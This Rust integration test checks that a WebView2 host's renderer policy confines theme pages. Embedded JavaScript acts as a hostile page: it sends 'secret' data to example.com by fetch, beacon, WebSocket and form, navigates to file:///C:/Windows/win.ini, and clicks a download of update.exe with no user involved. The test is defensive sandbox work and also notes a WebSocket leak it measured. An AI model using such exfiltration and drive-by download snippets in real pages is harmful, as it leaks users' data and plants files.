//! RND-002 in a real WebView2: the portable `glint-renderer` policy is wired
//! to the engine the way the Windows host has to do it (WIN-004), and code
//! inside a theme page tries to get out. Needs the WebView2 Runtime, which
//! Windows 11 and the hosted Windows runners have.
#![cfg(windows)]

#[path = "../../glint-renderer/tests/support/mod.rs"]
mod support;

#[path = "support/webview.rs"]
mod webview;

use std::time::Duration;

use glint_renderer::{RefusalReason, RendererPolicy, RequestKind};
use support::{ENTRY, Home, open};
use webview::{Setup, View, pump};
use windows::core::{HSTRING, w};

/// Runs in the page. Reports `name=outcome` lines; `allowed` is a leak.
const ATTEMPTS: &str = r#"(async () => {
  const wait = (ms) => new Promise((done) => setTimeout(done, ms));
  const lines = [];
  const attempt = async (name, run) => {
    let outcome;
    try {
      outcome = await Promise.race([run(), wait(4000).then(() => 'timeout')]);
    } catch (error) {
      outcome = 'blocked ' + error.name;
    }
    await wait(100);
    lines.push(name + '=' + outcome);
  };
  const element = (tag, properties) => new Promise((done) => {
    const node = Object.assign(document.createElement(tag), properties);
    node.addEventListener('load', () => done('allowed'));
    node.addEventListener('error', () => done('blocked'));
    document.body.append(node);
  });
  await attempt('print', async () => {
    let asked = false;
    window.addEventListener('beforeprint', () => { asked = true; });
    window.print();
    return asked ? 'allowed' : 'blocked';
  });
  const frame = async (src) => {
    const node = Object.assign(document.createElement('iframe'), { src });
    document.body.append(node);
    await wait(500);
    node.remove();
    return 'requested';
  };
  await attempt('own-image', () => element('img', { src: '/assets/icon.svg' }));
  await attempt('own-style', () => element('link', { rel: 'stylesheet', href: '/assets/theme.css' }));
  await attempt('inline-script', async () => {
    document.body.append(Object.assign(document.createElement('script'), { textContent: 'window.ran = true' }));
    return window.ran ? 'allowed' : 'blocked';
  });
  await attempt('eval', async () => { (0, eval)('1'); return 'allowed'; });
  await attempt('remote-script', () => element('script', { src: 'https://example.com/remote.js' }));
  await attempt('mixed-image', () => element('img', { src: 'http://example.com/image.png' }));
  await attempt('other-package', () => element('img', { src: 'OTHER_PACKAGE' }));
  await attempt('fetch', async () => { await fetch('https://example.com/?secret', { mode: 'no-cors' }); return 'allowed'; });
  await attempt('beacon', async () => (navigator.sendBeacon('https://example.com/beacon', 'secret') ? 'requested' : 'blocked'));
  await attempt('web-socket', () => new Promise((done) => {
    const socket = new WebSocket('wss://example.com/');
    socket.onopen = () => done('allowed');
    socket.onerror = () => done('blocked');
  }));
  await attempt('worker', () => new Promise((done) => {
    const code = new Blob(["postMessage('ran')"], { type: 'text/javascript' });
    const worker = new Worker(URL.createObjectURL(code));
    worker.onmessage = () => done('allowed');
    worker.onerror = () => done('blocked');
  }));
  await attempt('form', async () => {
    const form = Object.assign(document.createElement('form'), { action: 'https://example.com/form' });
    document.body.append(form);
    form.submit();
    await wait(500);
    return 'requested';
  });
  await attempt('https-frame', () => frame('https://example.com/frame'));
  await attempt('file-frame', () => frame('file:///C:/Windows/win.ini'));
  window.chrome.webview.postMessage('attempts:' + lines.join('\n'));
})();"#;

/// Runs in the page once it has no CSP.
const SECOND_LAYER: &str = r#"(() => {
  const add = (tag, properties) =>
    document.body.append(Object.assign(document.createElement(tag), properties));
  const post = (text) => window.chrome.webview.postMessage(text);
  add('script', { src: 'https://script.invalid/x.js' });
  add('img', { src: 'https://image.invalid/x.png' });
  add('iframe', { src: 'https://frame.invalid/' });
  fetch('https://fetch.invalid/', { mode: 'no-cors' })
    .then((response) => post('fetch ' + response.type), (error) => post('fetch ' + error));
  navigator.sendBeacon('https://beacon.invalid/', 'x');
  for (const url of ['wss://web-socket.invalid/', 'LISTENER/']) {
    const socket = new WebSocket(url);
    socket.onclose = (event) => post(url + ' closed ' + event.code);
  }
  const form = Object.assign(document.createElement('form'), { action: 'https://form.invalid/' });
  document.body.append(form);
  setTimeout(() => form.submit(), 3000);
})();"#;

#[test]
fn a_theme_page_cannot_leave_its_package() {
    let home = Home::new();
    let files = [
        (
            "dist/panel/main.js",
            "window.chrome.webview.postMessage('theme-ready:' + location.origin);",
        ),
        ("assets/theme.css", "body { background: rgb(1, 2, 3); }"),
        (
            "assets/icon.svg",
            r#"<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"/>"#,
        ),
    ];
    let package = home.install("fixture.one", &files);
    let other = open(&home.install("fixture.two", &files));
    let data = tempfile::tempdir().unwrap();

    let view = View::new(
        RendererPolicy::new(open(&package)),
        data.path(),
        Setup::default(),
    );
    let (page, origin) = {
        let policy = view.policy.borrow();
        let origin = policy.origin();
        (
            origin.url(ENTRY).unwrap(),
            origin.base_url().trim_end_matches('/').to_owned(),
        )
    };
    unsafe { view.webview.Navigate(&HSTRING::from(&page)) }.unwrap();
    // The packaged script ran, in the package's own origin.
    assert_eq!(view.message("theme-ready:"), origin);
    assert_eq!(view.policy.borrow().log().entries().count(), 0);

    view.run(&ATTEMPTS.replace("OTHER_PACKAGE", &other.url("assets/icon.svg").unwrap()));
    let outcomes = view.message("attempts:");
    println!("{outcomes}");

    // Every navigation leaves the page where it is.
    for script in [
        "location.href = 'https://example.com/?secret'",
        "location.href = 'file:///C:/Windows/win.ini'",
        "location.href = 'data:text/html,secret'",
        "location.href = 'mailto:someone@example.com'",
        "location.href = 'OTHER_PAGE'",
        "window.open('https://example.com/popup')",
        "Object.assign(document.createElement('a'), { href: 'https://example.com/link', target: '_blank' }).click()",
    ] {
        view.run(&script.replace("OTHER_PAGE", &other.url(ENTRY).unwrap()));
        pump(Duration::from_millis(700), || false);
        assert_eq!(view.url(), page, "{script}");
    }
    let logged = |view: &View, reason, target: &str| {
        view.has_logged(RequestKind::Navigation, reason, target)
    };
    assert!(
        logged(&view, RefusalReason::LocalFile, "file://"),
        "{:?}",
        view.policy.borrow().log()
    );
    // What a host bug would do: the policy stops it as well.
    let _ = unsafe { view.webview.Navigate(w!("file:///C:/Windows/win.ini")) };
    pump(Duration::from_millis(700), || false);
    assert_eq!(view.url(), page);

    for entry in view.policy.borrow().log().entries() {
        println!(
            "{:?} {} {} x{}",
            entry.kind, entry.reason, entry.target, entry.count
        );
    }

    let allowed: Vec<_> = outcomes
        .lines()
        .filter(|line| line.ends_with("=allowed"))
        .collect();
    assert_eq!(allowed, ["own-image=allowed", "own-style=allowed"]);
    use RefusalReason::{Csp, LocalFile, OtherPackage, OtherScheme, Remote};
    use RequestKind::{CspViolation, Navigation, NewWindow};
    let other = other.base_url().trim_end_matches('/');
    for (kind, reason, target) in [
        (CspViolation, Csp, "script-src-elem inline"),
        (CspViolation, Csp, "script-src eval"),
        (CspViolation, Csp, "script-src-elem https://example.com"),
        (CspViolation, Csp, "img-src http://example.com"),
        (CspViolation, Csp, "connect-src https://example.com"),
        (CspViolation, Csp, "connect-src wss://example.com"),
        (CspViolation, Csp, "worker-src blob"),
        (CspViolation, Csp, "form-action https://example.com"),
        (CspViolation, Csp, "frame-src https://example.com"),
        // For its own scheme the engine reports no host.
        (CspViolation, Csp, "img-src glint"),
        (Navigation, Remote, "https://example.com"),
        (Navigation, LocalFile, "file://"),
        (Navigation, OtherPackage, other),
        (Navigation, OtherScheme, "mailto:"),
        (Navigation, OtherScheme, "data:"),
        (NewWindow, Remote, "https://example.com"),
    ] {
        assert!(
            view.has_logged(kind, reason, target),
            "{kind:?} {reason} {target} is not logged"
        );
    }
    let log = format!("{:?}", view.policy.borrow().log());
    assert!(!log.contains("secret"), "{log}");

    // The second layer, with the CSP out of the way. The names cannot resolve,
    // so a log entry comes from the host and not from the network.
    view.without_csp.set(true);
    view.messages.borrow_mut().clear();
    unsafe { view.webview.Reload() }.unwrap();
    view.message("theme-ready:");
    // A WebSocket gets a real listener, to see whether anything stops it.
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let socket = format!("ws://{}", listener.local_addr().unwrap());
    view.run(&SECOND_LAYER.replace("LISTENER", &socket));
    let mut reached = false;
    pump(Duration::from_secs(10), || {
        reached |= listener.accept().is_ok();
        false
    });
    assert_eq!(view.url(), page);
    let seen = |kind, target| view.has_logged(kind, Remote, target);
    for (kind, target) in [
        (RequestKind::Resource, "https://script.invalid"),
        (RequestKind::Resource, "https://image.invalid"),
        (RequestKind::Resource, "https://fetch.invalid"),
        (RequestKind::Resource, "https://beacon.invalid"),
        (RequestKind::Resource, "wss://web-socket.invalid"),
        (RequestKind::Resource, socket.as_str()),
        (RequestKind::Frame, "https://frame.invalid"),
        (Navigation, "https://form.invalid"),
    ] {
        println!(
            "second layer: {kind:?} {target} seen={}",
            seen(kind, target)
        );
    }
    println!("second layer: the WebSocket reached its listener: {reached}");
    println!("second layer: {:?}", view.messages.borrow());
    for entry in view.policy.borrow().log().entries() {
        if entry.target.contains(".invalid") {
            println!("second layer: {:?} {}", entry.kind, entry.target);
        }
    }
    // Measured: WebView2 raises no event for a WebSocket and lets it out. Only
    // `connect-src 'none'` stops it (docs/security/renderer-policy.md).
    assert!(reached || seen(RequestKind::Resource, &socket));
    for (kind, target) in [
        (RequestKind::Resource, "https://script.invalid"),
        (RequestKind::Resource, "https://image.invalid"),
        (RequestKind::Resource, "https://fetch.invalid"),
        (RequestKind::Resource, "https://beacon.invalid"),
        (RequestKind::Frame, "https://frame.invalid"),
    ] {
        assert!(seen(kind, target), "the host did not see {target}");
    }
    assert!(
        seen(Navigation, "https://form.invalid")
            || seen(RequestKind::Resource, "https://form.invalid"),
        "the host did not see the form"
    );
    // The CSP blocked none of these.
    assert!(
        view.policy
            .borrow()
            .log()
            .entries()
            .all(|entry| entry.kind != CspViolation || !entry.target.contains(".invalid"))
    );
}

/// Clicks a link that downloads, without a user. `HREF` is where it leads.
const DOWNLOAD: &str = "(() => {
  const link = document.createElement('a');
  link.download = 'update.exe';
  link.href = HREF;
  document.body.append(link);
  link.click();
})();";

/// What the page made itself, and what is in its package.
const FILES: [(&str, &str); 2] = [
    ("blob", "URL.createObjectURL(new Blob(['MZ']))"),
    ("own file", "'/assets/file.txt'"),
];

#[test]
fn a_theme_page_saves_no_file() {
    let home = Home::new();
    let files = [
        (
            "dist/panel/main.js",
            "window.chrome.webview.postMessage('theme-ready');",
        ),
        ("assets/file.txt", "a file"),
    ];
    let package = home.install("fixture.saves", &files);
    for (file, href) in FILES {
        // Neither layer first, to see what a page could do without them.
        let mut can_save = false;
        for (name, without_csp, handler) in [
            ("neither", true, false),
            ("handler alone", true, true),
            ("sandbox alone", false, false),
            ("host", false, true),
        ] {
            let (data, folder) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
            let setup = Setup {
                saves_files_in: (!handler).then(|| folder.path().to_owned()),
                ..Setup::default()
            };
            let view = View::new(RendererPolicy::new(open(&package)), data.path(), setup);
            view.without_csp.set(without_csp);
            let page = view.load(ENTRY);
            view.run(&DOWNLOAD.replace("HREF", href));
            pump(Duration::from_secs(5), || false);
            let saved: Vec<_> = std::fs::read_dir(folder.path())
                .unwrap()
                .map(|entry| entry.unwrap().file_name())
                .collect();
            let refused: Vec<_> = view
                .policy
                .borrow()
                .log()
                .entries()
                .map(|entry| format!("{:?} {} {}", entry.kind, entry.reason, entry.target))
                .collect();
            println!("{file}, {name}: saved {saved:?}, refused {refused:?}");
            assert_eq!(view.url(), page);
            if name == "neither" {
                can_save = !saved.is_empty();
                assert!(can_save || file != "blob", "the test shows nothing");
            } else {
                assert!(saved.is_empty(), "{file}, {name}: {saved:?}");
            }
            // The sandbox refuses before the engine asks the host.
            let stopped_by_handler = refused.iter().any(|entry| entry.starts_with("Download "));
            assert_eq!(
                stopped_by_handler,
                can_save && name == "handler alone",
                "{file}, {name}"
            );
        }
    }
}
